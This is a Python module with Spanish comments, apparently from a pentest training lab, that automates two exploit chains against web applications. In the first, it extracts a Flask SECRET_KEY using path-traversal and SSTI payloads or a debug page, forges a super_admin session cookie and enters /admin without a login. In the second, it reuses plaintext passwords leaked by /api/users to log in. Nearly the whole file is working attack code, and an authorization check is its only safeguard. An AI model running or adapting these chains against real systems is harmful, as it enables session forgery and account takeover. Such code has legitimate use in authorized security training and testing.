"""Exploit chains: encadenar vulnerabilidades como un pentester real.

Un escaner reporta vulnerabilidades sueltas. Un atacante las ENCADENA.

  CHAIN-1  Flask session forgery (takeover sin credenciales)
    1. Path Traversal / SSTI / debug  ->  exfiltra SECRET_KEY del codigo
    2. Con el SECRET_KEY se FORJA una cookie de sesion de admin
       (Flask firma la sesion con itsdangerous + SECRET_KEY)
    3. Acceso a /admin SIN login -> control total

  CHAIN-2  Information disclosure -> account takeover
    1. /api/users expone credenciales
    2. Se reutiliza el credential en /login -> sesion autenticada

Solo contra targets autorizados. Los payloads son PoC de deteccion,
no cargas destructivas.
"""
from __future__ import annotations

import hashlib
import re
from dataclasses import dataclass, field
from datetime import datetime
from typing import Any, Dict, List, Optional

import requests

from lab import target_policy

try:
    from itsdangerous import URLSafeTimedSerializer  # noqa: F401
    _HAS_ITS = True
except ImportError:
    _HAS_ITS = False


@dataclass
class ChainStep:
    name: str
    ok: bool
    detail: str
    evidence: Dict[str, Any] = field(default_factory=dict)


@dataclass
class ChainResult:
    chain: str
    success: bool
    timestamp: str
    steps: List[ChainStep] = field(default_factory=list)
    impact: str = ""

    def to_dict(self) -> dict:
        from dataclasses import asdict
        return asdict(self)


_SECRET_RE = re.compile(
    r"""SECRET_KEY['"]?\s*[:=]\s*['"]([^'"]{6,})['"]""")


def _extract_secret(text: str) -> Optional[str]:
    if not text:
        return None
    m = _SECRET_RE.search(text)
    if m:
        return m.group(1)
    # variantes: app.secret_key = "..."
    m = re.search(r"""secret_key['"]?\s*[:=]\s*['"]([^'"]{6,})['"]""",
                  text, re.IGNORECASE)
    return m.group(1) if m else None


def _flask_sign_session(secret: str, payload: dict) -> Optional[str]:
    """Replica la firma de cookie de sesion de Flask para FORJARLA.

    Flask usa itsdangerous con:
      salt='cookie-session', serializer=TaggedJSONSerializer,
      signer=HMAC-SHA1, derivacion de clave 'hmac'.
    """
    if not _HAS_ITS:
        return None
    try:
        from flask.json.tag import TaggedJSONSerializer
        from itsdangerous import URLSafeTimedSerializer
        signer_kwargs = {"key_derivation": "hmac",
                         "digest_method": hashlib.sha1}
        s = URLSafeTimedSerializer(
            secret, salt="cookie-session",
            serializer=TaggedJSONSerializer(),
            signer_kwargs=signer_kwargs)
        return s.dumps(payload)
    except Exception:
        return None


def chain_flask_session_forge(base_url: str,
                              timeout: float = 6.0) -> ChainResult:
    """Path Traversal/SSTI/debug -> SECRET_KEY -> cookie admin forjada."""
    base = base_url.rstrip("/")
    res = ChainResult(chain="flask-session-forge", success=False,
                      timestamp=datetime.now().isoformat())
    sess = requests.Session()
    sess.headers["User-Agent"] = "CyberSec-CMS-Lab Chain (Educational)"

    # ---- Paso 1: exfiltrar SECRET_KEY por varios vectores ----
    secret = None
    src = ""
    vectors = [
        ("path-traversal", "GET", f"{base}/download/",
         {"file": "../app.py"}),
        ("path-traversal-cms", "GET", f"{base}/download/",
         {"file": "../cms/app.py"}),
        ("ssti-config", "GET", f"{base}/preview",
         {"template": "{{ config['SECRET_KEY'] }}"}),
        ("ssti-config2", "GET", f"{base}/preview",
         {"template": "{{ config.SECRET_KEY }}"}),
        ("debug-page", "GET", f"{base}/debug", None),
    ]
    for vname, method, url, params in vectors:
        try:
            r = sess.get(url, params=params, timeout=timeout)
        except requests.RequestException:
            continue
        body = r.text or ""
        cand = _extract_secret(body)
        # SSTI puede devolver el secret directo (no como SECRET_KEY=...)
        if not cand and "ssti" in vname and r.status_code == 200:
            # heuristica: el preview devuelve el valor renderizado
            m = re.search(r"<div>([^<]{6,80})</div>", body)
            if m and "{{" not in m.group(1):
                cand = m.group(1).strip()
        if cand and cand.lower() not in ("none", "changeme", ""):
            secret = cand
            src = vname
            res.steps.append(ChainStep(
                "exfiltrar SECRET_KEY", True,
                f"SECRET_KEY obtenido via {vname}",
                {"vector": vname, "secret_preview": secret[:6] + "...",
                 "url": url}))
            break

    if not secret:
        res.steps.append(ChainStep(
            "exfiltrar SECRET_KEY", False,
            "No se pudo exfiltrar el SECRET_KEY (sin path-traversal/"
            "SSTI/debug explotables o secret no embebido)."))
        res.impact = "Cadena detenida en paso 1."
        return res

    # ---- Paso 2: forjar cookie de sesion de admin ----
    forged = _flask_sign_session(secret, {
        "user_id": 1, "username": "admin",
        "role": "super_admin", "_fresh": True,
    })
    if not forged:
        res.steps.append(ChainStep(
            "forjar sesion", False,
            "itsdangerous/flask no disponible para firmar la cookie."))
        res.impact = ("SECRET_KEY exfiltrado pero no se pudo firmar "
                      "(falta itsdangerous).")
        return res
    res.steps.append(ChainStep(
        "forjar cookie de sesion admin", True,
        "Cookie 'session' firmada con el SECRET_KEY robado",
        {"cookie_preview": forged[:24] + "..."}))

    # ---- Paso 3: usar la cookie forjada para entrar a /admin ----
    sess.cookies.clear()
    sess.cookies.set("session", forged)
    try:
        adm = sess.get(f"{base}/admin", timeout=timeout,
                       allow_redirects=False)
    except requests.RequestException as e:
        res.steps.append(ChainStep("acceso a /admin", False, str(e)))
        return res

    got_admin = (adm.status_code == 200
                 and "login" not in (adm.url or "").lower()
                 and ("dashboard" in adm.text.lower()
                      or "admin" in adm.text.lower()
                      or "panel" in adm.text.lower()))
    if got_admin:
        res.steps.append(ChainStep(
            "acceso a /admin SIN credenciales", True,
            "Panel admin accesible con la cookie forjada",
            {"http_status": adm.status_code,
             "len": len(adm.text)}))
        res.success = True
        res.impact = ("TAKEOVER COMPLETO: con el SECRET_KEY exfiltrado "
                      f"(via {src}) se forjo una sesion de super_admin "
                      "y se accedio al panel sin contrasena.")
    else:
        res.steps.append(ChainStep(
            "acceso a /admin", False,
            f"La cookie forjada no fue aceptada (HTTP {adm.status_code}). "
            "El secret puede ser incorrecto o el server no usa cookie-session."))
        res.impact = "SECRET_KEY exfiltrado; forja no aceptada."
    return res


def chain_disclosure_to_takeover(base_url: str,
                                 timeout: float = 6.0) -> ChainResult:
    """/api/users expone credenciales -> reuso en /login."""
    base = base_url.rstrip("/")
    res = ChainResult(chain="disclosure-to-takeover", success=False,
                      timestamp=datetime.now().isoformat())
    sess = requests.Session()

    try:
        r = sess.get(f"{base}/api/users", timeout=timeout)
        data = r.json() if r.status_code == 200 else {}
    except Exception:
        data = {}
    users = data.get("users") if isinstance(data, dict) else None
    if not (isinstance(users, list) and users):
        res.steps.append(ChainStep(
            "exponer credenciales", False,
            "/api/users no expone usuarios (o requiere auth)."))
        return res

    creds = [(u.get("username"), u.get("password"))
             for u in users
             if isinstance(u, dict) and u.get("password")]
    if not creds:
        res.steps.append(ChainStep(
            "exponer credenciales", False,
            "/api/users responde pero sin campo password."))
        return res
    res.steps.append(ChainStep(
        "exponer credenciales", True,
        f"{len(creds)} credenciales en claro expuestas en /api/users",
        {"sample_user": creds[0][0]}))

    # reusar el primer credential que sea admin/super_admin si hay
    target = None
    for u in users:
        if isinstance(u, dict) and u.get("role") in (
                "admin", "super_admin") and u.get("password"):
            target = (u["username"], u["password"])
            break
    target = target or creds[0]

    sess.cookies.clear()
    try:
        sess.post(f"{base}/login",
                  data={"username": target[0], "password": target[1]},
                  timeout=timeout)
        adm = sess.get(f"{base}/admin", timeout=timeout,
                       allow_redirects=False)
    except requests.RequestException as e:
        res.steps.append(ChainStep("reuso de credencial", False, str(e)))
        return res

    if adm.status_code == 200 and "login" not in (adm.url or "").lower():
        res.steps.append(ChainStep(
            "reuso de credencial -> sesion autenticada", True,
            f"Login exitoso como '{target[0]}' con la contrasena filtrada",
            {"user": target[0]}))
        res.success = True
        res.impact = ("ACCOUNT TAKEOVER: la contrasena expuesta por "
                      "/api/users permitio autenticarse directamente.")
    else:
        res.steps.append(ChainStep(
            "reuso de credencial", False,
            f"Login no concedio acceso (HTTP {adm.status_code})."))
    return res


CHAINS = {
    "flask-session-forge": chain_flask_session_forge,
    "disclosure-to-takeover": chain_disclosure_to_takeover,
}


def run_all_chains(base_url: str, timeout: float = 6.0,
                   authorized: bool = False) -> List[ChainResult]:
    # RNF-02: hosts externos solo con autorizacion explicita.
    target_policy.check(base_url, authorized=authorized,
                        what="las exploit chains")
    base_url = target_policy.normalize(base_url)
    return [fn(base_url, timeout) for fn in CHAINS.values()]


if __name__ == "__main__":
    import sys
    tgt = target_policy.cli_target(sys.argv, what="las exploit chains")
    for cr in run_all_chains(tgt,
                             authorized="--authorized" in sys.argv[1:]):
        d = cr.to_dict()
        print(f"\n=== {d['chain']} -> "
              f"{'EXITO' if d['success'] else 'no'} ===")
        for s in d["steps"]:
            print(f"  [{'ok' if s['ok'] else 'x '}] {s['name']}: "
                  f"{s['detail']}")
        if d["impact"]:
            print(f"  impacto: {d['impact']}")
